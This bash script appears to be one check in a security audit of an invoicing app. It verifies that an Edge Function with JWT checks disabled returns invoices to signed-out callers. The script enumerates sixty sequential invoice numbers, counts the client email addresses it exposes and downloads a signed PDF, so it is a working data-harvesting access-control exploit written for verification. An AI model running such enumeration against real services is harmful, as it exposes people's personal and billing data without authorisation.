#!/usr/bin/env bash
# Finding 8. The invoice-pdf Edge Function has verify_jwt = false, uses the service
# role and never checks the caller. Checklist item 9.
set -uo pipefail
source "$(dirname "$0")/lib.sh"

section "8. The invoice-pdf function answers anyone who knows a studio's slug (checklist item 9)"
note "Studio slugs are in every invoice link (/i/alder/INV-2026-0007), and invoice numbers count up from 0001."

req "Signed out: open one of Alder's invoices through the function" \
  POST "/functions/v1/invoice-pdf" anon \
  -H "Content-Type: application/json" -d '{"workspace": "alder", "number": "INV-2026-0007"}'
first_status="$STATUS"
signed_path="$(jq -r '.pdfUrl // empty' "$LAST_BODY" | sed -E 's#^https?://[^/]+##')"

note ""
note "### Signed out: walk the invoice numbers INV-2026-0001 to INV-2026-0060"
opened=0
emails=""
for n in $(seq 1 60); do
  number="$(printf 'INV-2026-%04d' "$n")"
  code="$(curl -sS -o "$LAST_BODY" -w '%{http_code}' -X POST "$API_URL/functions/v1/invoice-pdf" \
    -H "apikey: $ANON_KEY" -H "Authorization: Bearer $ANON_KEY" -H "Content-Type: application/json" \
    -d "{\"workspace\": \"alder\", \"number\": \"$number\"}")"
  if [ "$code" = 200 ] && jq -e '.invoice.number' "$LAST_BODY" >/dev/null 2>&1; then
    opened=$((opened + 1))
    emails="$emails $(jq -r '.invoice.clients.email' "$LAST_BODY")"
  fi
done
distinct="$(printf '%s\n' $emails | sort -u | grep -c . || true)"
note "Opened $opened of 60 invoices, naming $distinct distinct client email addresses."

pdf_status="-"
if [ -n "$signed_path" ]; then
  req "Signed out: download the PDF from the signed URL the function returned" GET "$signed_path" none
  pdf_status="$STATUS"
fi

if [ "$first_status" = 200 ] && [ "$opened" -gt 0 ]; then
  verdict 08 OPEN "signed out: the function returned $opened of 60 invoices with client emails, and its signed URL served the PDF (HTTP $pdf_status)"
else
  verdict 08 CLOSED "signed out: the function returned HTTP $first_status and opened $opened of 60 invoices"
fi
